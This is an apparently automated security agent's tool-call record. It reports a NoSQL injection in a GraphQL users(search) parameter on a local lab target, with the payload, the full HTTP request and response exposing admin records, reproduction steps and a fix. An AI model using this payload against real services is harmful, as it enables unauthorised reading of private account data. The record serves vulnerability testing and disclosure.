# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"search={\"is_admin\":true} 返回 admin/admin2; search={} 返回 5 个用户; /graphql introspection 显示 Query.users 与 UserType.flag; 容器核查 mongo viewtheadmins.user 中 admin2.flag 为空字符串(容器 FLAG 环境变量为空)。","parameter":"query -\u003e users(search, options)","payload":"search={\"is_admin\": true}","reproduction":"1) POST /graphql, body {\"query\":\"{ users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email flag } }\"}; 2) 服务端把 search 反序列化为 filter 调用 User.objects().filter(is_admin=True), 响应返回 admin 与 admin2 两个管理员 (默认前端查询只返回 user1-3)。search={} 可返回全部 5 条用户。schema 中 UserType 暴露 flag 字段。","request":"POST /api/users HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 136\r\n\r\n{\"query\": \"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email } }\"}","response":"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 200\r\n\r\n{\"users\":[{\"email\":\"admin@heytheregotrythis.com\",\"username\":\"admin\"},{\"email\":\"admin2@goodyoutriedsomethingelse.com\",\"username\":\"admin2\"}]}","severity":"high","solution":"服务端不要将用户输入的 JSON 直接作为 Mongo 查询条件; 使用白名单字段与类型校验, 过滤 $ 开头操作符, 并在服务端强制 is_admin 过滤与字段级权限控制。","summary":"POST /graphql 与 /api/users 的 users(search, options) 参数将 JSON 直接传给 mongoengine query.filter, 前端仅以 is_admin:false 过滤普通用户。攻击者可注入任意 Mongo 查询条件, 绕过 is_admin 限制读取 admin/admin2 管理员记录, 包括 flag 字段, 造成敏感数据越权泄露。","target":"http://127.0.0.1:5003","title":"GraphQL users(search) 参数 NoSQL 注入导致管理员数据越权读取 / NoSQL injection in GraphQL search argument","type":"nosql-injection"},"identifier":"report_nosql_injection"}
```

